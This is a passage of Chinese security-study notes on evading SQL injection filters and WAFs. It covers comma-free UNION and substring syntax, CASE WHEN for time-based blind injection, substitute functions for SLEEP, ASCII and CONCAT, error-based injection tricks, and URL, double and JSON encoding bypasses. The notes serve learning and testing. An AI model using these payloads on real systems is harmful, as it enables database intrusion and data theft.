- **数据库差异**：`SUBSTRING(str FROM pos FOR len)` 和 `POSITION(sub IN str)` 属于 ANSI SQL 语法，PostgreSQL 也支持；SQL Server 的 `SUBSTRING()` 不支持 `FROM ... FOR ...`，但可以用 `LIKE` 模式匹配（例如 `LIKE 's%'`）规避。



例：
![](20261221_201929%201.jpg)



#### ==3. `UNION SELECT` 多列拼接绕过：`JOIN`==

联合查询需要保证前后 `SELECT` 的列数一致。当逗号被过滤时，无法直接写 `UNION SELECT 1, 2, 3`，此时可以通过**派生表（子查询）水平拼接**的方式构造多列结果：

例：
```
-- 含逗号：构造 3 列
SELECT id, username, email FROM users WHERE id = -1
UNION SELECT 1, 2, 3;

-- 绕过写法：每张子查询表输出 1 列，通过 JOIN 横向合并为 3 列
SELECT id, username, email FROM users WHERE id = -1
UNION SELECT * FROM (SELECT 1) AS a
  JOIN (SELECT 2) AS b
  JOIN (SELECT 3) AS c;
```



- **原理与约束**：每个 `(SELECT ...)` 生成一张 1 行 1 列的临时表，经过 `JOIN` 笛卡尔积拼接后成为 1 行 3 列的结果集，整个过程完全没有逗号。
    
- **语法细节**：
    
    - MySQL 要求 `FROM` 子句中的每个派生表必须拥有**独立的别名**（如上面的 `a`、`b`、`c`）。
        
    - 在 PostgreSQL 等语法更严格的数据库中，`JOIN` 必须带 `ON` 条件或改用 `CROSS JOIN`，因此写成 `CROSS JOIN` 的通用性更强（在 MySQL 和 PostgreSQL 中均有效）。
        
    - 如果需要同时提取多条记录，还可以结合 `GROUP_CONCAT(table_name)`（默认单参数无逗号）或 `GROUP_CONCAT(table_name SEPARATOR '|')` 放入其中一个子查询中。



#### 4. 条件判断绕过：`CASE WHEN`

时间盲注或布尔盲注常使用 `IF(condition, true_expr, false_expr)`，里面包含两个逗号。标准 SQL 提供的 `CASE WHEN` 结构可以完全替代它：

例：
```
-- 含逗号：IF 函数（MySQL）
SELECT IF(1=1, SLEEP(3), 0);

-- 绕过写法：CASE WHEN 表达式（几乎所有主流数据库均通用）
SELECT CASE WHEN (1=1) THEN SLEEP(3) ELSE 0 END;
```




#### 5. 字符构造、区间比较与多值枚举绕过

除了核心结构外，构造常量或做范围筛选时也有常见替代：

例：
```
-- 1) 十六进制替代 CHAR(97, 98, 99)（MySQL 常见，同时可绕过引号过滤）
SELECT 0x616263;  -- 等价于 'abc'

-- 2) BETWEEN ... AND ... 替代 GREATEST/LEAST 或多条件范围判断
SELECT ASCII(SUBSTR(database() FROM 1 FOR 1)) BETWEEN 97 AND 122;

-- 3) 逻辑 OR 替代 IN (1, 2, 3)
SELECT * FROM users WHERE id = 1 OR id = 2 OR id = 3;
```

- **关于 `||` 字符串拼接的常见误区**：在 PostgreSQL、SQLite 和 Oracle 中，可以用 `'a' || 'b'` 替代 `CONCAT('a', 'b')` 来消除逗号；但在 **MySQL 默认配置下**，`||` 表示逻辑 `OR` 而非字符串拼接（除非显式开启了 `PIPES_AS_CONCAT` SQL 模式），这一点在学习测试和审计时很容易混淆。




#### 6. 传输与解析层差异绕过（补充）

除了纯 SQL 语法替换，如果防护逻辑与后端应用存在**解析不一致**，还会出现编码层面的绕过：

- **URL 编码 / 双重编码**：将 `,` 编码为 `%2c` 或 `%252c`，当过滤器只检查原始请求串而后端框架多做了一次解码时，过滤就会失效。
    
- **宽字节 / Unicode 归一化差异**：极少数涉及前端/网关与后端字符集或归一化规则不一致的场景，可能在清洗后还原出 `,`。











## 函数过滤绕过（找替换函数）
**函数过滤绕过**是理解“为什么黑名单/正则防御容易失效”的关键切入点。

应用层或 WAF 如果仅针对具体函数名编写正则（例如拦截 `\bsleep\s*\(`、`substr(`、`concat(`），通常存在两个先天缺陷：**一是过滤层的字符串匹配与数据库的 SQL 词法/语法解析存在差异**，**二是 SQL 生态本身拥有大量语义等价的函数、语法形式与系统变量**




### 词法与语法变形（针对规则匹配本身）

这类手法不更换函数，而是改变函数在请求文本中的书写形态，使简易正则无法命中，但数据库仍能正常解析执行。

- **大小写混合**：绝大多数数据库（如 MySQL、SQL Server、Oracle）的内置函数名不区分大小写。例如 `SlEeP(5)`、`sUbStR(...)`、`CoNcAt(...)` 可绕过区分大小写的匹配规则。
    
- **注释与空白符干扰（注意数据库解析差异）**：
    
    - **括号内部插注释或换行**：在参数两侧添加注释或多余括号（如 `sleep(/*x*/5)`、`sleep(%0a5)`、`sleep((5))`），可打断同时匹配参数的严格正则（如 `sleep\s*\(\s*\d+\s*\)`）。
        
    - **函数名与左括号之间**：PostgreSQL 与 SQL Server 通常允许在函数名和 `(` 之间插入空格或注释；但在 **MySQL 默认配置（未开启 `IGNORE_SPACE`）** 下，多数内置函数名与 `(` 之间不能直接插空格或普通 `/**/` 注释（否则报错）。相对常见的是利用 MySQL 特有的**版本内联注释**，例如：



例：
```
SELECT /*!50000sleep*/(5);
SELECT /*!50000concat*/(0x61, 0x62);
```

只要数据库版本号满足条件，MySQL 会直接执行注释内的函数名，而缺乏 SQL 解析能力的过滤规则可能将其当作普通注释忽略。

- **单次替换引发的双写绕过**：若后端使用类似 `str.replace("sleep", "")` 的单次剔除逻辑而非直接拦截，输入 `slsleepeep(5)` 经剔除中间的 `sleep` 后会重新拼接为 `sleep(5)`。
    
- **模式名限定前缀**：在部分数据库中，可通过显式指定系统模式调用函数，从而打断对函数前缀边界的匹配。例如在 PostgreSQL 中使用 `pg_catalog.pg_sleep(5)` 或 `pg_catalog.substring(...)`。

- **特殊关键字语法（无逗号形式）**：SQL 标准中的部分函数支持自然语言风格的参数分隔，既能规避 `func(` 的习惯写法，也能同时绕过逗号过滤：

例：
```
SELECT SUBSTRING('admin' FROM 1 FOR 1);
SELECT POSITION('d' IN 'admin');
```





### ==等价函数与无函数替代（核心绕过类别）==

当 WAF 或代码规则将某些高危函数名列入严格黑名单后，测试者通常会转向语义等价的内置函数、系统变量或查询构造方式。具体可用性通常随数据库版本和权限配置而变化。


#### 1. 字符串截取类（盲注逐字符读取）

|**被过滤目标**|**常见等价替代 / 变形（MySQL 为例）**|**原理与跨库说明**|
|---|---|---|
|`SUBSTR()` / `SUBSTRING()`|`MID(str, pos, len)`|功能与 `SUBSTRING()` 基本一致（MySQL 常用）|
|`SUBSTR()`|`RIGHT(LEFT(str, pos), 1)`|组合截取单个字符；例如 `RIGHT(LEFT('abcd', 2), 1)` 结果为 `'b'`|
|`SUBSTR()`|`LPAD(str, pos, 'a')` / `RPAD(...)`|截断到指定长度，再配合 `RIGHT()` 或字符串比对逐位提取|
|含逗号截取|`SUBSTRING(str FROM pos FOR len)`|PostgreSQL 也支持该写法，SQL Server 可用 `LEFT`/`RIGHT`/`STUFF`；Oracle 一般使用 `SUBSTR` 或 `REGEXP_SUBSTR`|




#### 2. 字符编码与比较类（绕过引号或转换函数）

|**被过滤目标**|**常见等价替代 / 变形（MySQL 为例）**|**原理与说明**|
|---|---|---|
|`ASCII()`|`ORD(str)`|对单字节 ASCII 字符结果与 `ASCII()` 相同，多字节字符返回编码整数值|
|`ASCII()`|`CONV(HEX(str), 16, 10)`|先转为十六进制字符串，再转为十进制数值|
|`CHAR()`|十六进制字面量 `0x6162`|直接用十六进制表示字符串，无需函数与单引号|
|编码类函数整体禁用|直接使用 `LIKE`、`REGEXP`/`RLIKE` 或不等号比较|直接以字符串或十六进制做布尔判断（注意 MySQL 默认校对规则一般不区分大小写，需精确区分时可搭配 `BINARY`）|

例：
```
-- 不使用 ASCII() / SUBSTR() 的布尔比较思路示意
SELECT 1 WHERE USER() LIKE 'r%';
SELECT 1 WHERE USER() REGEXP '^ro';
SELECT 1 WHERE LEFT(USER(), 1) = 0x72;
```


例：
![](Pasted%20image%2020261221210540.png)







#### 3. 字符串拼接与聚合类

| **被过滤目标**        | **常见等价替代 / 变形**                       | **原理与跨库说明**                                                         |
| ---------------- | ------------------------------------- | ------------------------------------------------------------------- |
| `CONCAT()`       | `CONCAT_WS(sep, s1, s2, ...)`         | 带分隔符拼接（MySQL / PostgreSQL 等支持）                                      |
| `CONCAT()`       | `                                     |                                                                     |
| `GROUP_CONCAT()` | `LIMIT offset, 1` 或 `JSON_ARRAYAGG()` | 不做多行合并改为逐行读取，或在 MySQL 5.7.22+ 等支持 JSON 聚合的版本改用 `JSON_ARRAYAGG(col)` |





#### 4. 时间延迟类（时间盲注）

|**被过滤目标**|**常见等价替代 / 变形**|**原理与说明**|
|---|---|---|
|`SLEEP()`|`BENCHMARK(count, expr)`|在 MySQL 中重复执行哈希等表达式（如 `SHA1('a')`）消耗 CPU 制造耗时|
|`SLEEP()` / `BENCHMARK()`|**重查询延时（笛卡尔积）**|对多张系统表（如 `information_schema.columns`）执行交叉连接 `CROSS JOIN`，人为拉长查询耗时|
|`SLEEP()`|**复杂正则回溯**|构造长字符串后用复杂量词执行 `RLIKE`/`REGEXP` 匹配制造计算延迟（受正则引擎实现限制，MySQL 8.0 换用 ICU 正则引擎后与旧版表现不同）|
|`SLEEP()`|`GET_LOCK(name, timeout)`|当同名锁已被另一会话占用时，等待超时可产生较精确延时|
|跨库对应|PostgreSQL / SQL Server / Oracle|PostgreSQL：`pg_sleep(n)`、`generate_series()` 重计算；SQL Server：`WAITFOR DELAY '0:0:5'`（多需堆叠查询）；Oracle：`DBMS_PIPE.RECEIVE_MESSAGE()` 或有权限时的 `DBMS_LOCK.SLEEP()`|

例：
![](20261221_204905.jpg)







#### 5. 条件判断与流程控制类

- **`IF(cond, a, b)` 被过滤时**：
    
    - 首选标准 SQL 的 **`CASE WHEN cond THEN a ELSE b END`**，在主流数据库中通用性极强。
        
    - 在 MySQL 中也可用 **`ELT((cond) + 1, b, a)`**：当条件为假（`0`）时取第 1 项 `b`，为真（`1`）时取第 2 项 `a`。
        
    - 配合 `IFNULL()`、`NULLIF()`、`COALESCE()` 或子查询短路逻辑实现分支。





#### 6. 报错注入类（回显型）

在 MySQL 中，若 `UPDATEXML()` 与 `EXTRACTVALUE()` 被拦截，常见替代包括（均高度依赖具体 MySQL 版本及应用是否开启错误回显）：

- **`FLOOR(RAND(0)*2)` + `GROUP BY`**：利用主键冲突触发 `Duplicate entry ... for key 'group_key'`。
    
- **GTID 相关函数**：如部分 5.6/5.7+ 环境中的 `GTID_SUBSET()`、`GTID_SUBTRACT()`，传入非法 GTID 字符串时可能在报错信息中回显参数值。
    
- **`EXP()` 溢出报错**：部分旧版本 MySQL 中对按位取反后的子查询求幂可能触发 `DOUBLE value is out of range`。
    
- **空间或 JSON 解析函数**：如 `ST_LatFromGeoHash()`、`JSON_KEYS()` 等在非法格式下可能回显错误数据片段。




#### 7. 信息获取与长度计算类

- **用系统变量代替无参函数**：`@@version`、`@@datadir`、`@@hostname` 等不带括号，常能绕过只匹配 `func()` 模式的规则。
    
- **同义系统函数互换**：`DATABASE()` / `SCHEMA()`；`USER()` / `SYSTEM_USER()` / `SESSION_USER()` / `CURRENT_USER()`（注意 `USER()` 表示客户端连接凭证，`CURRENT_USER()` 表示实际匹配到的授权账号，语义略有区别）。
    
- **长度函数互换**：`LENGTH()`（字节数）/ `OCTET_LENGTH()` / `CHAR_LENGTH()`（字符数）/ `BIT_LENGTH()`（比特数）。

例：
![](20261221_210553.jpg)













### 编码与协议层辅助变形

在函数到达数据库前，如果过滤层（WAF 或网关）与后端业务框架在解码、解析上不一致，函数名本身还会被进一步伪装：

- **双重 URL 编码**：例如后端在框架层之外又额外执行了一次 `urldecode`，使单次解码检测的 WAF 漏过编码后的函数名。
    
- **JSON Unicode 转义**：在 JSON 接口中将 `"sleep(5)"` 写成 `"\u0073leep(5)"`。若 WAF 未解析 JSON 转义而直接做文本正则匹配，后端反序列化后会还原为明文函数。
    
- **传输层切割**：如配合分块传输（Chunked Encoding）或 HTTP 参数污染（HPP），在解析逻辑不一致的代理与服务器之间拆散函数关键字。











![](20261221_210809.jpg)
































































